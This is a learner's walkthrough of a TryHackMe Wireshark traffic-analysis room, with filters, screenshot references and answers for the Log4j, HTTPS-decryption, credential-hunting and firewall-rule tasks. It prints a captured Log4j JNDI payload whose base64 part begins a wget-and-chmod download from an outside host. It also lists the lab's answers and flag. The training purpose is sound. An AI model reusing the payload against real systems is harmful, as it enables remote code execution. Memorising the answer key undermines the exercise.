• Payload data in the user agent field. | • `(http.user_agent contains "sqlmap") or (http.user_agent contains "Nmap") or (http.user_agent contains "Wfuzz") or (http.user_agent contains "Nikto")` |

![Wireshark - http user agent analysis](https://cdn-images.tryhackme.com/user-uploads/66c44fd9733427ea1181ad58/room-content/66c44fd9733427ea1181ad58-1761745344894.png)

**Log4j Analysis**

A proper investigation starts with prior research on threats and anomalies going to be hunted. Let's review the knowns on the "Log4j" attack before launching Wireshark.

**Log4j vulnerability analysis in a nutshell:**

| **Notes** | **Wireshark Filters** |
| --- | --- |
| **Research outcomes** for grabbing the low-hanging fruits:
• The attack starts with a "POST" request
• There are known cleartext patterns: "**jndi:ldap**" and "**Exploit.class**". | • `http.request.method == "POST"`
• `(ip contains "jndi") or ( ip contains "Exploit")`
• `(frame contains "jndi") or ( frame contains "Exploit")`
• `(http.user_agent contains "$") or (http.user_agent contains "==")` |

![Wireshark - http log4j analysis](https://cdn-images.tryhackme.com/user-uploads/66c44fd9733427ea1181ad58/room-content/66c44fd9733427ea1181ad58-1761745344924.png)

Detecting suspicious activities in chunked files is easy and a great way to learn how to focus on the details. **Now use the Use the `"~/Desktop/exercise-pcaps/http/user-agent.pcap"` file to answer questions 1 to 2 and the `"~/Desktop/exercise-pcaps/http/http.pcapng"` file to answer questions 3 to 4.**

**Answer the questions below**

> Investigate the user agents. What is the number of anomalous  "user-agent" types?
> 

6 ( Run the query: http.user_agent , then apply the User-Agent field as a filter. )

![image.png](SOC%20L1%20-%206%204%20Wireshark%20Traffic%20Analysis/image%2016.png)

> What is the packet number with a subtle spelling difference in the user agent field?
> 

52 ( If you check the User-Agent field on line 52, it shows "Mozilla". )

> Locate the "Log4j" attack starting phase. What is the packet number?
> 

444 run the query: (ip contains "jndi") or ( ip contains "Exploit)

> Locate the "Log4j" attack starting phase and decode the base64 command. What is the IP address contacted by the adversary?
> 

62[.]210[.]130[.]250

Copy the value, then use CyberChef to decode it from Base64.
${jndi:ldap://45.137.21.9:1389/Basic/Command/Base64/d2dldCBodHRwOi8vNjIuMjEwLjEzMC4yNTAvbGguc2g7Y2htb2QgK3

![image.png](SOC%20L1%20-%206%204%20Wireshark%20Traffic%20Analysis/image%2017.png)

### Task 8 - Encrypted Protocol Analysis: Decrypting HTTPS

**Decrypting HTTPS Traffic**

When investigating web traffic, analysts often run across encrypted traffic. This is caused by using the Hypertext Transfer Protocol Secure (HTTPS) protocol for enhanced security against spoofing, sniffing and intercepting attacks. HTTPS uses TLS protocol to encrypt communications, so it is impossible to decrypt the traffic and view the transferred data without having the encryption/decryption key pairs. As this protocol provides a good level of security for transmitting sensitive data, attackers and malicious websites also use HTTPS. Therefore, a security analyst should know how to use key files to decrypt encrypted traffic and investigate the traffic activity.

The packets will appear in different colours as the HTTP traffic is encrypted. Also, protocol and info details (actual URL address and data returned from the server) will not be fully visible. The first image below shows the HTTP packets encrypted with the TLS protocol.

**Additional information for HTTPS:**

| **Notes** | **Wireshark Filter** |
| --- | --- |
| **"HTTPS Parameters"** for grabbing the low-hanging fruits:
• **Request:** Listing all requests
• **TLS:** Global TLS search
• TLS Client Request
• TLS Server response
• Local Simple Service Discovery Protocol (SSDP)
**Note:** SSDP is a network protocol that provides advertisement and discovery of network services. | • `http.request`
• `tls`
• `tls.handshake.type == 1`
• `tls.handshake.type == 2`
• `ssdp` |

![Wireshark - https encrypted communication](https://cdn-images.tryhackme.com/user-uploads/66c44fd9733427ea1181ad58/room-content/66c44fd9733427ea1181ad58-1761754046978.png)

Similar to the TCP three-way handshake process, the TLS protocol has its handshake process. The first two steps contain "Client Hello" and "Server Hello" messages. The given filters show the initial hello packets in a capture file. These filters are helpful to spot which IP addresses are involved in the TLS handshake.

- Client Hello: `(http.request or tls.handshake.type == 1) and !(ssdp)`
- Server Hello: `(http.request or tls.handshake.type == 2) and !(ssdp)`

![Wireshark - tls client and server hello messages](https://cdn-images.tryhackme.com/user-uploads/66c44fd9733427ea1181ad58/room-content/66c44fd9733427ea1181ad58-1761754046970.png)

![Wireshark - tls client and server hello messages](https://cdn-images.tryhackme.com/user-uploads/66c44fd9733427ea1181ad58/room-content/66c44fd9733427ea1181ad58-1761754046975.png)

An encryption key log file is a text file that contains unique key pairs to decrypt the encrypted traffic session. These key pairs are automatically created (per session) when a connection is established with an SSL/TLS-enabled webpage. As these processes are all accomplished in the browser, you need to configure your system and use a suitable browser (Chrome and Firefox support this) to save these values as a key log file. To do this, you will need to set up an environment variable and create the SSLKEYLOGFILE, and the browser will dump the keys to this file as you browse the web. SSL/TLS key pairs are created per session at the connection time, so it is important to dump the keys during the traffic capture. Otherwise, it is not possible to create/generate a suitable key log file to decrypt captured traffic. You can use the "right-click" menu or **"Edit --> Preferences --> Protocols --> TLS"** menu to add/remove key log files.

**Adding key log files with the "right-click" menu:**

![Wireshark - https adding keylogfile to decrypt https traffic step-1](https://cdn-images.tryhackme.com/user-uploads/66c44fd9733427ea1181ad58/room-content/66c44fd9733427ea1181ad58-1761754046987.gif)

**Adding key log files with the "Edit --> Preferences --> Protocols --> TLS"**

![Wireshark - https adding keylogfile to decrypt https traffic step-2](https://cdn-images.tryhackme.com/user-uploads/66c44fd9733427ea1181ad58/room-content/66c44fd9733427ea1181ad58-1761754047498.gif)

**Viewing the traffic with/without the key log files:**

![Wireshark - viewing the traffic with and without a key log file](https://cdn-images.tryhackme.com/user-uploads/66c44fd9733427ea1181ad58/room-content/66c44fd9733427ea1181ad58-1761754046981.gif)

The above image shows that the traffic details are visible after using the key log file. Note that the packet details and bytes pane provides the data in different formats for investigation. Decompressed header info and HTTP2 packet details are available after decrypting the traffic. Depending on the packet details, you can also have the following data formats:

- Frame
- Decrypted TLS
- Decompressed Header
- Reassembled TCP
- Reassembled SSL

Detecting suspicious activities in chunked files is easy and a great way to learn how to focus on the details. **Now use the `"Desktop/exercise-pcaps/https/Exercise.pcap"` file to put your skills into practice and answer the questions below!**

Answer the questions below

> What is the frame number of the "Client Hello" message sent to "[accounts.google.com](http://accounts.google.com/)"?
> 

16 (Server name is written on line 16)

![image.png](SOC%20L1%20-%206%204%20Wireshark%20Traffic%20Analysis/image%2018.png)

> Decrypt the traffic with the "KeysLogFile.txt" file. What is the number of HTTP2 packets?
> 

115 (First, add the .txt file by clicking View, then Preferences.)

![image.png](SOC%20L1%20-%206%204%20Wireshark%20Traffic%20Analysis/image%2019.png)

Then choose Protocols, then select TLS.

![image.png](SOC%20L1%20-%206%204%20Wireshark%20Traffic%20Analysis/image%2020.png)

> Go to Frame 322. What is the authority header of the HTTP2 packet?
> 

safebrowsing[.]googleapis[.]com

![image.png](SOC%20L1%20-%206%204%20Wireshark%20Traffic%20Analysis/image%2021.png)

> Investigate the decrypted packets and find the flag! What is the flag?
> 

FLAG{THM-PACKETMASTER}

![image.png](SOC%20L1%20-%206%204%20Wireshark%20Traffic%20Analysis/image%2022.png)

then save all settings

![image.png](SOC%20L1%20-%206%204%20Wireshark%20Traffic%20Analysis/image%2023.png)

![image.png](SOC%20L1%20-%206%204%20Wireshark%20Traffic%20Analysis/image%2024.png)

### Task 9 - Bonus: Hunt Cleartext Credentials!

**Bonus: Hunt Cleartext Credentials!**

Up to here, we discussed how to inspect the packets for specific conditions and spot anomalies. As mentioned in the first room, Wireshark is not an IDS, but it provides suggestions for some cases under the expert info. However, sometimes anomalies replicate the legitimate traffic, so the detection becomes harder. For example, in a cleartext credential hunting case, it is not easy to spot the multiple credential inputs and decide if there is a brute-force attack or if it is a standard user who mistyped their credentials.

As everything is presented at the packet level, it is hard to spot the multiple username/password entries at first glance. The detection time will decrease when an analyst can view the credential entries as a list. Wireshark has such a feature to help analysts who want to hunt cleartext credential entries.

Some Wireshark dissectors (FTP, HTTP, IMAP, pop and SMTP) are programmed to extract cleartext passwords from the capture file. You can view detected credentials using the **"Tools --> Credentials"** menu. This feature works only after specific versions of Wireshark (v3.1 and later). Since the feature works only with particular protocols, it is suggested to have manual checks and not entirely rely on this feature to decide if there is a cleartext credential in the traffic. Once you use the feature, it will open a new window and provide detected credentials. It will show the packet number, protocol, username and additional information. This window is clickable; clicking on the packet number will select the packet containing the password, and clicking on the username will select the packet containing the username info. The additional part prompts the packet number that contains the username.

![Wireshark - credentials](https://cdn-images.tryhackme.com/user-uploads/6131132af49360005df01ae3/room-content/c8266feccc3836c97ed4fdbd81befc20.png)

**Answer the questions below**

> Use the "Desktop/exercise-pcaps/bonus/Bonus-exercise.pcap" file. What is the packet number of the credentials using "HTTP Basic Auth"?
> 

237 (Go to Tools, then select the section for the last packet.)

![image.png](SOC%20L1%20-%206%204%20Wireshark%20Traffic%20Analysis/image%2025.png)

> What is the packet number where "empty password" was submitted?
> 

170 Follow > type stream

![image.png](SOC%20L1%20-%206%204%20Wireshark%20Traffic%20Analysis/image%2026.png)

 

### Task 10 - Bonus: Actionable Results!

**Bonus: Actionable Results!**

You have investigated the traffic, detected anomalies and created notes for further investigation. What is next? Not every case investigation is carried out by a crowd team. As a security analyst, there will be some cases you need to spot the anomaly, identify the source and take action. Wireshark is not all about packet details; it can help you to create firewall rules ready to implement with a couple of clicks. You can create firewall rules by using the **"Tools --> Firewall ACL Rules"** menu. Once you use this feature, it will open a new window and provide a combination of rules (IP, port and MAC address-based) for different purposes. Note that these rules are generated for implementation on an outside firewall interface.

Currently, Wireshark can create rules for:

- Netfilter (iptables)
- Cisco IOS (standard/extended)
- IP Filter (ipfilter)
- IPFirewall (ipfw)
- Packet filter (pf)
- Windows Firewall (netsh new/old format)

![Wireshark - firewall acl rules](https://cdn-images.tryhackme.com/user-uploads/6131132af49360005df01ae3/room-content/448e790da3f31b8566547cd03804b282.png)

Answer the questions below

> Use the "Desktop/exercise-pcaps/bonus/Bonus-exercise.pcap" file. Select packet number 99. Create a rule for "IPFirewall (ipfw)". What is the rule for "denying source IPv4 address"?
> 

add deny ip from 10.121.70.151 to any in  ( Tools > firewall ACL rules)

![image.png](SOC%20L1%20-%206%204%20Wireshark%20Traffic%20Analysis/image%2027.png)

> Select packet number 231. Create "IPFirewall" rules. What is the rule for "allowing destination MAC address"?
> 

add allow MAC 00:d0:59:aa:af:80 any in

![image.png](SOC%20L1%20-%206%204%20Wireshark%20Traffic%20Analysis/image%2028.png)

### Task 11 - Conclusion

**Congratulations!** You just finished the "Wireshark: Traffic Analysis" room.

In this room, we covered how to use the Wireshark to detect anomalies and investigate events of interest at the packet level. Now, we invite you to complete the Wireshark challenge room: [**Carnage**](https://tryhackme.com/room/c2carnage), [**Warzone 1**](https://tryhackme.com/r/room/warzoneone) and [**Warzone 2**](https://tryhackme.com/r/room/warzonetwo).

Wireshark is a good tool for starting a network security investigation. However, it is not enough to stop the threats. A security analyst should have IDS/IPS knowledge and extended tool skills to detect and prevent anomalies and threats. As the attacks are getting more sophisticated consistently, the use of multiple tools and detection strategies becomes a requirement. The following rooms will help you step forward in network traffic analysis and anomaly/threat detection.